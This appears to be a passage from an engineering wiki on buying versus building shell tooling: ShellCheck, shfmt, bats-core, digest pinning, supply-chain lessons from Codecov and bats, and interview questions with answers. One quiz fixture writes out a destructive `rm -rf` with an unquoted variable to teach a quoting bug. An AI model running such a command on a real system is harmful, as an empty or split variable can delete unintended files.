- Bound resources: ShellCheck's dataflow can use "too much CPU/RAM" on several-thousand-line scripts, so set `--extended-analysis=false` (v0.11.0) or, on a build from current master, `local` or `none` for generated files instead of letting a CI job time out (shellcheck man page, v0.11.0 and master).
- The lab fixtures use `example.invalid`, a reserved name that cannot resolve, and no real credentials; keep it that way when reproducing an exfiltration pattern for a test.

## The principal's view

The decision a staff-plus engineer owns is not "ShellCheck or not" but where the organization spends its three innovation tokens and who answers for each purchase.
The default allocation:

| Component | Decision | Why |
|---|---|---|
| Static analysis | buy ShellCheck, pinned | the parser and dataflow are the capital cost; see [[ShellCheck-Internals]] |
| Formatting | buy shfmt, pinned | one canonical layout ends review noise; see [[shfmt]] |
| Test runner | buy bats-core (or ShellSpec, shUnit2) | a runner is a commodity; see [[bats-core]] |
| Pinning and verification | build a thin manifest check on `sha256sum` or `shasum` | the contract is yours; the primitive is not |
| Exit-status contract | build the adapter | one interpretation, in one file |
| Organization-specific policy | build on `shfmt --to-json` or a typed AST, never on text | the rule is yours; the parser should not be |
| Packaging and bootstrap | buy (Nix, Homebrew, containers) | see [[Installer-Script-Design]] and [[writeShellApplication]] |
| Inventory and ownership data | build, small | it is your estate; see [[Shell-Estate-Inventory-and-Risk-Ranking]] and [[Ownership-and-On-Call-for-Scripts]] |

The trade-off to name aloud is control versus carry.
Building buys control (any rule, any dialect, no upstream timeline) and costs a permanent maintenance line; buying buys carry (someone else tracks bash and POSIX) and costs upgrade review, a license obligation, and a supply-chain surface.
The honest downside of buying here is the release lag: a release over 15 months old with a live master means you either run a binary missing fixes or take on a Haskell build that needs 2GB of RAM, and that choice belongs in the decision record, not in a CI file.

Use a different tool when the cost curves point away from shell altogether.
If a script has grown tests, a state machine, and a config schema, the right purchase is a language with a type system, and the work is a migration; see [[Migrating-Shell-to-Real-Languages]] and the RFC template in [[Playbook-Write-a-Toolchain-Migration-RFC]].
Rollout of the bought tools across teams, including baselines and severity ramps, is the subject of [[Org-Shell-Standards-and-Lint-Rollout]]; the paved road that makes the adapter and manifest the default is [[Golden-Paths-for-Automation]].
Review the decision yearly, and sooner on three triggers: a release gap beyond a year while master moves, a CVE or incident in the tool's own supply chain, or the crossover year arriving in the model.

## Interview questions

> [!question] L5: Why can a `grep` check not replace ShellCheck for unquoted variables?
>
> > [!success]- Answer
> > Whether `$name` is a bug depends on quoting state, and quoting state is established by the grammar, not by the characters near the `$`.
> > Single quotes suppress expansion, double quotes allow it but stop field splitting, and a `#` only starts a comment where a token could start (POSIX.1-2024 XCU 2.2 and 2.3).
> > A line regex has no state, so on the lab corpus it flagged a comment, a single-quoted string, and a correctly quoted use, and missed `"$a"$b` and `${dir}`.
> >
> > Follow-up: What would you need to add to the regex to catch `"$a"$b`, and why does that not converge?

> [!question] L5: Predict the output of `naive-lint.sh t.sh`.
>
> The file `t.sh` holds three lines: `echo "$a"`, `rm -rf "$a"$b`, and `x='$HOME'`.
> What does the script print, and what is its exit status?
>
> > [!success]- Answer
> > It prints `3:x='$HOME'` and exits 1.
> > On line 1 the `$` follows a double quote, so it is skipped; on line 2 both `$a` and `$b` follow a double quote, so a real unquoted `$b` is missed; on line 3 the `$` follows a single quote, which the pattern does not exclude, so a literal is flagged.
> >
> > Follow-up: What does ShellCheck report for the same three lines?

> [!question] L5: Debug this CI step and list everything wrong with it.
>
> The step is `shellcheck $(git ls-files '*.sh') || true`.
>
> > [!success]- Answer
> > `|| true` discards exit 1 (findings), 2 to 4 (tool errors), and 127 (tool not installed), so the step is green on a runner without ShellCheck.
> > The unquoted `$(...)` splits file names on whitespace and globs the pieces.
> > The pattern `'*.sh'` misses extensionless scripts with a shell shebang.
> > A better step is `git ls-files -z` into `xargs -0`, run through an adapter that maps 0, 1, and everything else to different statuses, with a baseline or `--severity` for adoption.
> >
> > Follow-up: How does an adapter distinguish a missing tool from a tool that exited 127 itself?

> [!question] L6: When does build win, and what does the model leave out?
>
> Build costs 300 up front and 40 a year, and buy costs 10 up front and 200 a year.
>
> > [!success]- Answer
> > The lines cross at 290 / 160 = 1.8125 years, so build is first cheaper in year 2 (380 against 410 in the lab table).
> > The model leaves out maintenance growth as the language and dialects move, the risk of a compromised fetch, abandonment, and license obligations.
> > It also hides that the decision is most sensitive to `Ba`, the build's annual cost, which is the input people under-estimate.
> >
> > Follow-up: Which single input would you ask the proposer to defend first, and why?

> [!question] L6: What control would have caught a modified vendor script, and what would have limited the damage?
>
> A script your CI fetches was found to have been modified upstream for two months.
>
> > [!success]- Answer
> > A digest pinned in your repository and checked before execution would have failed on the first modified download; this is what the Codecov customer's `shasum` comparison did on 2021-04-01.
> > Limiting damage means a scrubbed environment (`env -i` with an allowlist), least-privilege tokens, and no secrets in the job that runs third-party code.
> > A digest in the same repository proves "unchanged", not "authentic", so add signature or attestation checks for provenance.
> >
> > Follow-up: Why is pinning a Git tag weaker than pinning a commit SHA, with a real CVE?

> [!question] L6: What are your options when you want a check that exists only on ShellCheck master?
>
> The newest release is over 15 months old.
>
> > [!success]- Answer
> > Run the release and accept the gap, build a pinned commit from source (a Haskell toolchain and about 2GB of RAM per the README), or wait.
> > Whichever you choose, pin the binary by digest, and test every enabled optional check against a known-bad fixture, because 0.11.0 silently ignores an unknown `enable=` name.
> > Record the choice with its review date so the gap is re-examined.
> >
> > Follow-up: How would you detect, in CI, that your `.shellcheckrc` enables a check the pinned binary lacks?

> [!question] L6: Why is the original Bats a case study in vendor risk, and what made the recovery possible?
>
> > [!success]- Answer
> > Development stalled, a call for maintainers could not get write access, the community forked on 2017-09-19, and the original was archived on 2021-04-29.
> > The MIT license let the fork continue as bats-core, which has a release in 2026.
> > Reversibility needs three things: a permissive license, an adapter so callers do not depend on the tool, and a decision record with the bus factor.
> >
> > Follow-up: How do you keep tests portable between bats-core and ShellSpec?

> [!question] L7+: What do you build for custom, organization-specific shell checks, and on what?
>
> > [!success]- Answer
> > Do not match text; build on a maintained parser's tree.
> > shfmt's `--to-json` emits a typed syntax tree whose format is versioned with the tool (a published JSON Schema arrives only in the unreleased 3.15.0), so a check is a tree walk in any language that ships and pins with the shfmt version.
> > ShellCheck documents optional checks but no extension point for user-written ones (searched 2026-11-29), so custom policy is built beside it, not inside it.
> > Each check needs a known-bad fixture and an owner, and it retires when a bought tool adds the same rule.
> >
> > Follow-up: What breaks when you upgrade shfmt, and how does the pin protect you?

> [!question] L7+: How do you decide between buying tools, building tools, and migrating languages?
>
> You inherit 4,000 shell scripts and a mandate to cut risk.
>
> > [!success]- Answer
> > Rank the estate by risk first (see the inventory note), because tools help most on the long tail and migration pays only on the few scripts that carry state or money.
> > Buy the parser-heavy tools for the whole estate, build the adapter and manifest once, and spend migration budget on the top risk decile.
> > Put a retirement trigger and a yearly review on each purchase, and compare options at a three-year horizon.
> >
> > Follow-up: What evidence would make you stop buying shell tooling and fund a rewrite instead?

> [!question] L7+: How do you answer legal, and what do you not claim?
>
> Legal asks whether running a GPL-3.0 linter in CI obliges you to publish your scripts.
>
> > [!success]- Answer
> > Separate the questions: running the tool as a separate process on your files is not the same as distributing its binary inside an image you ship, and the second case brings the license's source-offer terms.
> > The GPLv3 text supports the distinction (section 2 affirms unlimited permission to run the unmodified program; section 6 attaches the Corresponding Source duty to conveying object code), but the GNU GPL FAQ was not reachable for this note, so I state how it applies to your images as a question for counsel, not as a verified rule.
> > The engineering answer is to record the license in the decision, keep the tool out of shipped artifacts, and keep the adapter so a BSD or MIT alternative can replace it.
> >
> > Follow-up: What would you change if the linter were linked into your product?

## Related

Prerequisites: [[Incident-Reviews-of-Script-Failures]]

Next: [[Migrating-Shell-to-Real-Languages]]

See also: [[Playbook-Write-a-Toolchain-Migration-RFC]], [[Org-Shell-Standards-and-Lint-Rollout]], [[Golden-Paths-for-Automation]], [[Ownership-and-On-Call-for-Scripts]], [[Shell-Estate-Inventory-and-Risk-Ranking]], [[ShellCheck-Internals]], [[shfmt]], [[bats-core]], [[Supply-Chain-Pinning-and-Verification]], [[Piped-Installers]], [[xz-Utils-Backdoor]]

## Further reading

- [POSIX.1-2024 XCU 2, Shell Command Language](https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html) - sections 2.2 quoting, 2.3 token recognition, 2.10 grammar, and 2.8.2 exit status explain why parsing is the cost and why 126 and 127 exist.
- [POSIX.1-2024 `command` utility](https://pubs.opengroup.org/onlinepubs/9799919799/utilities/command.html) - the portable way to ask whether a tool exists.
- [POSIX.1-2024 `cksum`](https://pubs.opengroup.org/onlinepubs/9799919799/utilities/cksum.html) - the only checksum utility the standard names, a CRC, hence the probe for `sha256sum` or `shasum`.
- [ShellCheck manual page](https://raw.githubusercontent.com/koalaman/shellcheck/master/shellcheck.1.md) - the exit codes, rc-file lookup order, directives, and optional checks you depend on when you buy it.
- [ShellCheck README](https://raw.githubusercontent.com/koalaman/shellcheck/master/README.md) - license, build requirements, and the list of integrations.
- [shfmt manual page](https://raw.githubusercontent.com/mvdan/sh/master/cmd/shfmt/shfmt.1.scd) - dialects, EditorConfig behavior, `-d` and `-l` for CI, and `--to-json` for building checks on its parser.
- [Codecov Bash Uploader security update](https://about.codecov.io/security-update/) - the primary account of a shell script supply-chain compromise and how a checksum caught it.
- [NVD record for CVE-2025-30066](https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2025-30066) - the tag-repointing attack on a CI action that lints and diffs your repository.
- [GitHub Actions secure use](https://docs.github.com/en/actions/reference/security/secure-use) - the primary guidance on pinning actions to a full-length commit SHA.
- [bats-core README, "Why was this fork created?"](https://raw.githubusercontent.com/bats-core/bats-core/master/README.md) - the primary record of an abandoned dependency and its community recovery.
- [Software Engineering at Google, ch. 21 Dependency Management](https://abseil.io/resources/swe-book/html/ch21.html) - why importing is cheap and keeping is not.
- [Choose Boring Technology](https://mcfunley.com/choose-boring-technology) - the innovation-token argument for spending novelty where it pays.
